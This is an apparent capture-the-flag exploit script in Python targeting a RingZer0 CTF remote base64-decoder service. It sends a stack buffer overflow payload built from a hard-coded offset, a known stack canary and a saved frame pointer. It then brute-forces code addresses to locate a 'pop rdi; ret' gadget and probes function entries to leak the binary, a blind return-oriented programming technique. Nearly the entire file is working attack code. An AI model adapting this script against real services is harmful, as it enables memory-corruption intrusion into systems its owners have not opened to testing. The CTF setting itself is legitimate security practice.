#!/usr/bin/env python3
import base64
import socket
import struct
import time

HOST = "challenges.ringzer0ctf.com"
PORT = 10234
OFF = 520
CANARY = bytes.fromhex("00ab31cca2ee43db")
RBP = 0x00007FFFF81869B0
STOP = 0x400D44


def recv_prompt(sock, timeout=1.5):
    sock.settimeout(timeout)
    data = b""
    try:
        while b"Please enter your base 64 string:" not in data:
            chunk = sock.recv(4096)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    return data


def query_qwords(chain, timeout=0.25):
    payload = b"A" * OFF + CANARY + struct.pack("<Q", RBP)
    payload += b"".join(struct.pack("<Q", x) for x in chain)
    try:
        with socket.create_connection((HOST, PORT), timeout=2.0) as sock:
            recv_prompt(sock)
            sock.sendall(base64.b64encode(payload) + b"\n")
            sock.settimeout(timeout)
            data = b""
            while True:
                try:
                    chunk = sock.recv(8192)
                except socket.timeout:
                    break
                if not chunk:
                    break
                data += chunk
                if b"Thank you for using remote base64 decoder!" in data and timeout < 0.5:
                    break
            return data
    except Exception:
        return b""


def ok(data):
    return b"Thank you for using remote base64 decoder!" in data


def main():
    print(f"baseline={ok(query_qwords([STOP], timeout=0.7))}", flush=True)

    # In gcc's __libc_csu_init epilogue the byte sequence ends with
    # pop r15; ret (41 5f c3). Entering at +1 gives pop rdi; ret.
    pop_rdi = []
    for addr in range(0x400D40, 0x400F80):
        data = query_qwords([addr, 0x400000, STOP], timeout=0.18)
        if ok(data):
            print(f"ok-pop1 {addr:#x}", flush=True)
            pop_rdi.append(addr)
    print("pop1 candidates:", " ".join(hex(x) for x in pop_rdi), flush=True)

    for pop in pop_rdi:
        for func in range(0x400560, 0x4009A0, 0x10):
            data = query_qwords([pop, 0x400000, func, STOP], timeout=0.7)
            interesting = b"\x7fELF" in data or b"ELF" in data or len(data) > 620
            if interesting:
                tail = data[-220:].decode("latin1", errors="replace").replace("\n", "|")
                print(f"LEAKTRY pop={pop:#x} func={func:#x} len={len(data)} elf={b'ELF' in data} tail={tail}", flush=True)


if __name__ == "__main__":
    main()
